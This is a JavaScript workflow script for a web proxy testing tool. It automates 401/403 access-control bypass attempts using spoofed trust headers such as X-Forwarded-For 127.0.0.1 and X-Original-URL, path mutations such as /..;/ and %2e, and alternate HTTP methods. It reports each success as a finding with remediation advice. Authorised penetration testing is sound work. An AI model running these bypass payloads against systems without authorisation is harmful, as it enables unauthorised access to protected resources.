/**
 * ============================================================================
 *  ACTIVE WORKFLOW — 401/403 Bypass (headers + path + method)
 * ============================================================================
 *  WHAT IT DOES
 *    Takes a forbidden request (right-click one that returns 401/403) and throws
 *    the full bypass arsenal at it:
 *      - IP-spoof / trust headers (X-Forwarded-For, X-Original-URL, etc.)
 *      - Path mutations (/admin -> /admin/, /./admin, /admin/..;/, %2e, case)
 *      - HTTP method changes (GET -> POST, HEAD, OPTIONS, TRACE, custom)
 *    Reports any variant that flips the status to 2xx.
 *
 *  HOW TO RUN
 *    Right-click a 401/403 request -> Run workflow -> 403 Bypass.
 *
 *  @param {HttpInput} input
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request, response }, sdk) {
  if (!request) { sdk.console.log("403 Bypass: no request."); return; }

  const origCode = response ? response.getCode() : "?";
  const path = request.getPath();
  const method = request.getMethod();
  const isOk = (c) => c >= 200 && c < 300;

  const report = async (how, res) => {
    const code = res.response.getCode();
    sdk.console.log(`[403 Bypass] ${how} -> ${code}`);
    await sdk.findings.create({
      title: `Access-control bypass (${origCode} -> ${code}) via ${how}`,
      description:
        `Original ${method} ${path} on ${request.getHost()} returned ${origCode}. ` +
        `Bypass technique "${how}" returned ${code}. Verify the body contains real protected content ` +
        `(not a 200 error page). Fix: enforce authorization server-side on the canonical route; don't ` +
        `trust client headers, URL casing, or trailing-slash/encoding variants.`,
      reporter: "Active: 403 Bypass",
      request: res.request,
    });
  };

  // ---- 1) Header tricks ----
  const headerTricks = [
    ["X-Forwarded-For", "127.0.0.1"], ["X-Forwarded-For", "localhost"],
    ["X-Real-IP", "127.0.0.1"], ["X-Originating-IP", "127.0.0.1"],
    ["X-Remote-IP", "127.0.0.1"], ["X-Client-IP", "127.0.0.1"],
    ["X-Forwarded-Host", "localhost"], ["X-Host", "localhost"],
    ["X-Original-URL", path], ["X-Rewrite-URL", path],
    ["X-Custom-IP-Authorization", "127.0.0.1"], ["Referer", `https://${request.getHost()}${path}`],
  ];
  for (const [h, v] of headerTricks) {
    try {
      const spec = request.toSpec();
      spec.setHeader(h, v);
      const res = await sdk.requests.send(spec);
      if (isOk(res.response.getCode())) { await report(`header ${h}: ${v}`, res); return; }
    } catch (e) {}
  }

  // ---- 2) Path mutations ----
  const seg = path.replace(/\/+$/, "");
  const pathTricks = [
    `${path}/`, `${seg}/.`, `${seg}%2f`, `${seg}/..;/`, `${seg}/;/`, `${seg}%20`,
    `${seg}%09`, `${seg}?`, `${seg}#`, `${seg}.json`, `${seg}..;/`,
    seg.replace(/\/([^/]+)$/, (m, s) => "/" + s.toUpperCase()),  // case change last segment
    seg.replace(/\/([^/]+)$/, (m, s) => "/%2e/" + s),            // /./seg
  ];
  for (const np of pathTricks) {
    try {
      const spec = request.toSpec();
      try { spec.setPath(np); } catch (e) { continue; }
      const res = await sdk.requests.send(spec);
      if (isOk(res.response.getCode())) { await report(`path ${np}`, res); return; }
    } catch (e) {}
  }

  // ---- 3) Method changes ----
  for (const m of ["POST", "HEAD", "OPTIONS", "PUT", "TRACE", "PATCH", "GETX", "CONNECT"]) {
    if (m === method) continue;
    try {
      const spec = request.toSpec();
      try { spec.setMethod(m); } catch (e) { continue; }
      const res = await sdk.requests.send(spec);
      if (isOk(res.response.getCode())) { await report(`method ${m}`, res); return; }
    } catch (e) {}
  }

  sdk.console.log("403 Bypass: no bypass found with header/path/method tricks.");
}
